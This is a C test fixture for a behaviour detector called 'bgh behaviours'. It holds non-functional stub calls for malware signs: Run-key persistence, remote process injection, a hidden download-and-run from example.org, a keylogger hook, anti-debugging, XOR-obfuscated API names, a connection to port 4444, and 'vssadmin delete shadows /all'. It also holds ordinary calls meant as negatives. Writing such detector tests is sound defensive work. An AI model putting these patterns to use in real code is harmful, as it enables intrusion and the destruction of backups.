// The signs of many behaviours, for the tests of `bgh behaviours`. Only read,
// never run. It would do nothing useful anyway: handles are empty, sizes are
// zero, and results are ignored.
#include <winsock2.h>
#include <windows.h>
#include <shellapi.h>
#include <tlhelp32.h>
#include <urlmon.h>
#include <wininet.h>
#define KEEP __attribute__((noinline))

KEEP void starts_with_the_system(void) {
    HKEY key = 0;
    RegOpenKeyExA(HKEY_CURRENT_USER, "Software\\Microsoft\\Windows\\CurrentVersion\\Run", 0, KEY_SET_VALUE, &key);
    RegSetValueExA(key, "example", 0, REG_SZ, 0, 0);
}

KEEP void writes_there(HANDLE other, void *place) { WriteProcessMemory(other, place, "", 0, 0); }

KEEP void enters_another(DWORD id) {
    HANDLE other = OpenProcess(PROCESS_ALL_ACCESS, 0, id);
    void *place = VirtualAllocEx(other, 0, 0, MEM_COMMIT, PAGE_EXECUTE_READWRITE);
    writes_there(other, place);
    CreateRemoteThread(other, 0, 0, 0, 0, 0, 0);
}

KEEP void downloads(void) {
    URLDownloadToFileA(0, "http://example.org/setup.exe", "setup.exe", 0, 0);
    ShellExecuteA(0, "open", "setup.exe", 0, 0, SW_HIDE);
}

KEEP LRESULT CALLBACK key(int code, WPARAM w, LPARAM l) { return CallNextHookEx(0, code, w, l); }
KEEP void watches_keys(void) { SetWindowsHookExA(WH_KEYBOARD_LL, key, 0, 0); }

KEEP void looks_for_debugger(void) { if (IsDebuggerPresent()) ExitProcess(1); }

// "NtCreateThreadEx" and "NtUnmapViewOfSection"
static const unsigned char names[2][24] = {
    {0x64, 0x5e, 0x69, 0x58, 0x4f, 0x4b, 0x5e, 0x4f, 0x7e, 0x42, 0x58, 0x4f, 0x4b, 0x4e, 0x6f, 0x52, 0x2a},
    {0x64, 0x5e, 0x7f, 0x44, 0x47, 0x4b, 0x5a, 0x7c, 0x43, 0x4f, 0x5d, 0x65, 0x4c, 0x79, 0x4f, 0x49, 0x5e, 0x43, 0x45, 0x44, 0x2a},
};
KEEP char *plain(const unsigned char *data) {
    static char out[24];
    int i = 0;
    do out[i] = data[i] ^ 0x2a; while (out[i++]);
    return out;
}
KEEP void asks_by_hidden_name(void) {
    HMODULE library = GetModuleHandleA("ntdll.dll");
    GetProcAddress(library, plain(names[0]));
    GetProcAddress(library, plain(names[1]));
}

KEEP void contacts(void) {
    struct sockaddr_in to = {0};
    SOCKET s = socket(AF_INET, SOCK_STREAM, 0);
    to.sin_family = AF_INET;
    to.sin_port = htons(4444);
    to.sin_addr.s_addr = inet_addr("192.0.2.7");
    connect(s, (struct sockaddr *)&to, sizeof to);
    InternetConnectA(0, "files.example.com", 8443, 0, 0, INTERNET_SERVICE_HTTP, 0, 0);
}

KEEP void deletes_backups(void) { WinExec("vssadmin delete shadows /all", SW_HIDE); }
KEEP void only_one(void) { CreateMutexA(0, 1, "Global\\only-one-copy"); }

// Ordinary uses that must not be reported.
KEEP void ordinary(void) {
    HKEY settings = 0;
    RegCreateKeyA(HKEY_CURRENT_USER, "Software\\Example\\Settings", &settings);
    RegSetValueExA(settings, "size", 0, REG_DWORD, 0, 0);
    VirtualAlloc(0, 4096, MEM_COMMIT, PAGE_READWRITE);
    CreateProcessA("notepad.exe", 0, 0, 0, 0, 0, 0, 0, 0, 0);
}

int main(int count, char **arguments) {
    if (count == 1) return 0;
    starts_with_the_system();
    enters_another(count);
    downloads();
    watches_keys();
    looks_for_debugger();
    asks_by_hidden_name();
    contacts();
    deletes_backups();
    only_one();
    ordinary();
    return 0;
}
